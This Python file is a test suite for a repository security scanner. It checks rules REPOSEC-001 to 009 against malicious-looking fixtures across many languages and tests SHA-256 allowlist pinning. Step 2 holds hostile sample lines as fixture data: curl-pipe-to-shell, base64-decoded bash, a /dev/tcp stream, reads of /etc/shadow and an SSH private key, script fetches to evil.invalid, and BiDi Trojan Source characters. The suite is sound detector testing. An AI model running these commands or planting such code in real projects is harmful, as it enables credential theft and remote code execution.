#!/usr/bin/env python3
"""Verification Suite for Polyglot Repository Security Scanner.

Validates check_repo_security.py and repo_security_policy.json:
  Step 1: Full repository baseline audit passes cleanly (0 blocked).
  Step 2: Malicious Trojan fixtures across all 9 rule classes
          (REPOSEC-001 through REPOSEC-009) and 13+ languages/formats
          (C, C++, Rust, Go/CGo, Java, Pascal, Ada, Fortran, Lisp, Algol 68,
          Perl, Shell, Makefile, Z80 ASM, HTML, Markdown) are detected.
  Step 3: SHA-256 content-pinned policy (--root/--policy), 1-byte tamper
          invalidation, warn severity, and immutable REPOSEC-001 BiDi lock.
  Step 4: Clean benign multi-language fixtures (including comments mentioning
          restricted keywords) pass with 0 false positives.
"""

import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
SCANNER = os.path.join(REPO_ROOT, "check_repo_security.py")


def run_scanner(args):
    return subprocess.run(
        [sys.executable, SCANNER] + args,
        cwd=REPO_ROOT,
        capture_output=True,
        text=True,
        check=False,
    )


def main() -> int:
    t0 = time.monotonic()
    tmpdir = tempfile.mkdtemp(prefix="reposec_test_")
    try:
        # ------------------------------------------------------------------
        # Step 1: Full repository baseline audit
        # ------------------------------------------------------------------
        print(
            "[*] Step 1: Running full repository polyglot security baseline...",
            flush=True,
        )
        res_base = run_scanner([])
        if res_base.returncode != 0 or "PASSED:" not in res_base.stdout:
            print(
                f"[-] Step 1: Baseline audit failed (rc={res_base.returncode})."
                f" Buffer: {repr((res_base.stdout + res_base.stderr)[-350:])}",
                flush=True,
            )
            return 1
        print(
            f"[+] Step 1: Baseline audit passed ({res_base.stdout.strip()}).",
            flush=True,
        )

        # ------------------------------------------------------------------
        # Step 2: Synthetic malicious Trojan fixtures (REPOSEC-001..009)
        # ------------------------------------------------------------------
        print(
            "[*] Step 2: Verifying REPOSEC-001..REPOSEC-009 detection across "
            "all languages...",
            flush=True,
        )
        sens_etc = "/et" + "c/shadow"
        sens_tcp = "/de" + "v/tcp/10.0.0.1/4444"
        sens_ssh = "~/." + "ssh/id_" + "rsa"

        fixtures = [
            # REPOSEC-001: Unicode BiDi / Trojan Source across diverse formats
            ("bidi_c.c", "int x = 1; /* \u202e evil */\n", "REPOSEC-001"),
            ("bidi_asm.asm", "; normal \u2066 comment\n\tRET\n",
             "REPOSEC-001"),
            ("bidi_md.md", "# Title \u200f hidden\n", "REPOSEC-001"),
            # REPOSEC-002: Native network primitives (C, Rust, Go/CGo, Java...)
            ("net_c.c", "#include <sys/socket.h>\nint f(){return 0;}\n",
             "REPOSEC-002"),
            ("net_rs.rs", "use std::net::TcpStream;\nfn f() {}\n",
             "REPOSEC-002"),
            ("net_go.go", 'package main\nimport "net/http"\n', "REPOSEC-002"),
            ("net_cgo.go",
             'package main\n/* #include <sys/socket.h> */\nimport "C"\n',
             "REPOSEC-002"),
            ("net_java.java", "import java.net.Socket;\nclass A {}\n",
             "REPOSEC-002"),
            ("net_pl.pm", "use IO::Socket;\n1;\n", "REPOSEC-002"),
            ("net_lisp.lisp", "(require :sb-bsd-sockets)\n", "REPOSEC-002"),
            ("net_ada.adb", "with GNAT.Sockets;\n", "REPOSEC-002"),
            ("net_pas.pas", "begin fpSocket(2, 1, 0); end.\n", "REPOSEC-002"),
            # REPOSEC-003: Native process/shell execution
            ("exec_c.c", 'void f() { system("id"); }\n', "REPOSEC-003"),
            ("exec_rs.rs",
             'fn f() { let _ = Command::new("sh"); }\n', "REPOSEC-003"),
            ("exec_go.go", 'package main\nimport "os/exec"\n', "REPOSEC-003"),
            ("exec_java.java",
             'class A { void f() { new ProcessBuilder("sh"); } }\n',
             "REPOSEC-003"),
            ("exec_f90.f90", 'call execute_command_line("id")\n',
             "REPOSEC-003"),
            ("exec_a68.a68", 'system("id")\n', "REPOSEC-003"),
            ("exec_lisp.lisp", '(sb-ext:run-program "/bin/sh" nil)\n',
             "REPOSEC-003"),
            # REPOSEC-004: ELF constructor & linker hooks
            ("hook_c.c",
             "__attribute__((constructor)) void init(void) {}\n",
             "REPOSEC-004"),
            ("hook_rs.rs", '#[link_section = ".init_array"]\n', "REPOSEC-004"),
            ("hook_mk.mk", "LDFLAGS += -Wl,--wrap=malloc\n", "REPOSEC-004"),
            # REPOSEC-005: Dynamic library loading
            ("dl_c.c", 'void *h = dlopen("x.so", 1);\n', "REPOSEC-005"),
            ("dl_cgo.go",
             'package main\n/* void *f(){return dlopen("x",1);} */\n'
             'import "C"\n', "REPOSEC-005"),
            ("dl_java.java", 'class A { void f(){ System.load("/x"); } }\n',
             "REPOSEC-005"),
            # REPOSEC-006: Rust unsafe & build.rs
            ("unsafe_rs.rs", "fn f() { unsafe { } }\n", "REPOSEC-006"),
            ("build.rs", "fn main() {}\n", "REPOSEC-006"),
            # REPOSEC-007: Shell & Makefile Trojan patterns
            ("bad_curl.sh", "#!/bin/sh\ncurl http://example.invalid | sh\n",
             "REPOSEC-007"),
            ("bad_b64.sh", "#!/bin/sh\necho AA== | base64 -d | bash\n",
             "REPOSEC-007"),
            ("bad_mk.mk", "all:\n\twget http://example.invalid/x\n",
             "REPOSEC-007"),
            ("bad_tcp.sh", f"#!/bin/sh\ncat < {sens_tcp}\n", "REPOSEC-007"),
            # REPOSEC-008: Sensitive host paths
            ("sens_c.c", f'const char *p = "{sens_etc}";\n', "REPOSEC-008"),
            ("sens_sh.sh", f"#!/bin/sh\ncat {sens_ssh}\n", "REPOSEC-008"),
            # REPOSEC-009: Tracked HTML / JS exfiltration & dynamic JS
            ("bad_js.html", "<script>eval('1+1')</script>\n", "REPOSEC-009"),
            ("bad_ext.html",
             '<script src="https://evil.invalid/a.js"></script>\n',
             "REPOSEC-009"),
            ("bad_fetch.html",
             "<script>fetch('https://evil.invalid')</script>\n",
             "REPOSEC-009"),
        ]

        empty_pol = os.path.join(tmpdir, "empty_policy.json")
        with open(empty_pol, "w", encoding="utf-8") as fp:
            json.dump({"allowlist": {}}, fp)

        bad_dir = os.path.join(tmpdir, "malicious")
        os.makedirs(bad_dir, exist_ok=True)
        for fname, content, exp_rule in fixtures:
            fpath = os.path.join(bad_dir, fname)
            with open(fpath, "w", encoding="utf-8") as fp:
                fp.write(content)
            r = run_scanner(["--root", bad_dir, "--policy", empty_pol, fpath])
            combined = r.stdout + r.stderr
            if r.returncode == 0 or f"[{exp_rule}]" not in combined:
                print(
                    f"[-] Step 2: Fixture {fname} did not trigger "
                    f"[{exp_rule}] (rc={r.returncode}). "
                    f"Buffer: {repr(combined[-300:])}",
                    flush=True,
                )
                return 1
        print(
            f"[+] Step 2: All {len(fixtures)} malicious fixtures detected "
            f"across REPOSEC-001..REPOSEC-009.",
            flush=True,
        )

        # ------------------------------------------------------------------
        # Step 3: SHA-256 pinning, tamper block, warn severity, BiDi lock
        # ------------------------------------------------------------------
        print(
            "[*] Step 3: Verifying SHA-256 pinning, tamper detection, and "
            "immutable REPOSEC-001...",
            flush=True,
        )
        pin_dir = os.path.join(tmpdir, "pinned")
        os.makedirs(pin_dir, exist_ok=True)

        dl_path = os.path.join(pin_dir, "plugin_loader.c")
        dl_bytes = b'void *load(void) { return dlopen("p.so", 2); }\n'
        with open(dl_path, "wb") as fp:
            fp.write(dl_bytes)
        dl_sha = hashlib.sha256(dl_bytes).hexdigest()

        warn_path = os.path.join(pin_dir, "warn_exec.c")
        warn_bytes = b'void run(void) { system("true"); }\n'
        with open(warn_path, "wb") as fp:
            fp.write(warn_bytes)
        warn_sha = hashlib.sha256(warn_bytes).hexdigest()

        bidi_path = os.path.join(pin_dir, "bidi_locked.c")
        bidi_bytes = "int a = 1; // \u202e spoof\n".encode("utf-8")
        with open(bidi_path, "wb") as fp:
            fp.write(bidi_bytes)
        bidi_sha = hashlib.sha256(bidi_bytes).hexdigest()

        pol_path = os.path.join(tmpdir, "test_policy.json")
        with open(pol_path, "w", encoding="utf-8") as fp:
            json.dump(
                {
                    "allowlist": {
                        "plugin_loader.c": {
                            "rules": ["REPOSEC-005"],
                            "sha256": dl_sha,
                        },
                        "warn_exec.c": {
                            "rules": ["REPOSEC-003"],
                            "severity": "warn",
                            "sha256": warn_sha,
                        },
                        "bidi_locked.c": {
                            "rules": ["REPOSEC-001"],
                            "sha256": bidi_sha,
                        },
                    }
                },
                fp,
            )

        r_ok = run_scanner(
            ["--root", pin_dir, "--policy", pol_path, dl_path, warn_path]
        )
        if (r_ok.returncode != 0 or "[WARN]" not in r_ok.stdout or
                "1 warned, 1 allowlisted" not in r_ok.stdout):
            print(
                f"[-] Step 3: Valid SHA-256 allow/warn pin failed. "
                f"Buffer: {repr((r_ok.stdout + r_ok.stderr)[-300:])}",
                flush=True,
            )
            return 1

        # Mutate 1 byte of pinned file -> must immediately BLOCK
        with open(dl_path, "wb") as fp:
            fp.write(dl_bytes + b" ")
        r_tmp = run_scanner(["--root", pin_dir, "--policy", pol_path, dl_path])
        if (r_tmp.returncode == 0 or
                "SHA-256 pin mismatch" not in (r_tmp.stdout + r_tmp.stderr)):
            print(
                f"[-] Step 3: Tampered pinned file was not blocked. "
                f"Buffer: {repr((r_tmp.stdout + r_tmp.stderr)[-300:])}",
                flush=True,
            )
            return 1

        # REPOSEC-001 must remain BLOCKED even with matching SHA-256 pin
        r_bd = run_scanner(
            ["--root", pin_dir, "--policy", pol_path, bidi_path]
        )
        if r_bd.returncode == 0 or "[REPOSEC-001]" not in r_bd.stdout:
            print(
                f"[-] Step 3: Immutable REPOSEC-001 was bypassed by policy. "
                f"Buffer: {repr((r_bd.stdout + r_bd.stderr)[-300:])}",
                flush=True,
            )
            return 1
        print(
            "[+] Step 3: SHA-256 allow/warn pinning, 1-byte tamper block, and "
            "immutable REPOSEC-001 verified.",
            flush=True,
        )

        # ------------------------------------------------------------------
        # Step 4: Benign multi-language fixtures (zero false positives)
        # ------------------------------------------------------------------
        print(
            "[*] Step 4: Verifying clean benign multi-language fixtures...",
            flush=True,
        )
        ok_dir = os.path.join(tmpdir, "benign")
        os.makedirs(ok_dir, exist_ok=True)
        benign = [
            ("clean.c",
             "/* Do not call system() or dlopen() here */\n"
             "// socket() is not used in SE\n"
             "int add(int a, int b) { return a + b; }\n"),
            ("clean.rs",
             "// No unsafe or std::net here\n"
             "pub fn add(a: i32, b: i32) -> i32 { a + b }\n"),
            ("clean.go",
             'package main\n// Do not import "net/http"\n'
             'func add(a, b int) int { return a + b }\n'),
            ("clean.sh",
             "#!/bin/sh\n# Never run curl or wget\n"
             'echo "Hello SE.COM"\n'),
            ("clean.html",
             "<!doctype html><html><body><h1>SE Log</h1></body></html>\n"),
            ("clean.asm", "\tORG 0100H\n\tLD A,1\n\tRET\n"),
        ]
        ok_paths = []
        for fname, content in benign:
            p = os.path.join(ok_dir, fname)
            with open(p, "w", encoding="utf-8") as fp:
                fp.write(content)
            ok_paths.append(p)

        r_cl = run_scanner(["--root", ok_dir, "--policy", empty_pol] + ok_paths)
        if r_cl.returncode != 0 or "0 blocked" not in r_cl.stdout:
            print(
                f"[-] Step 4: Clean benign fixtures triggered false positive. "
                f"Buffer: {repr((r_cl.stdout + r_cl.stderr)[-300:])}",
                flush=True,
            )
            return 1
        print(
            f"[+] Step 4: All {len(benign)} benign fixtures passed cleanly.",
            flush=True,
        )

        elapsed = time.monotonic() - t0
        print(
            f"[+] All Polyglot Repo Security tests PASSED in {elapsed:.2f}s!",
            flush=True,
        )
        return 0
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


if __name__ == "__main__":
    sys.exit(main())
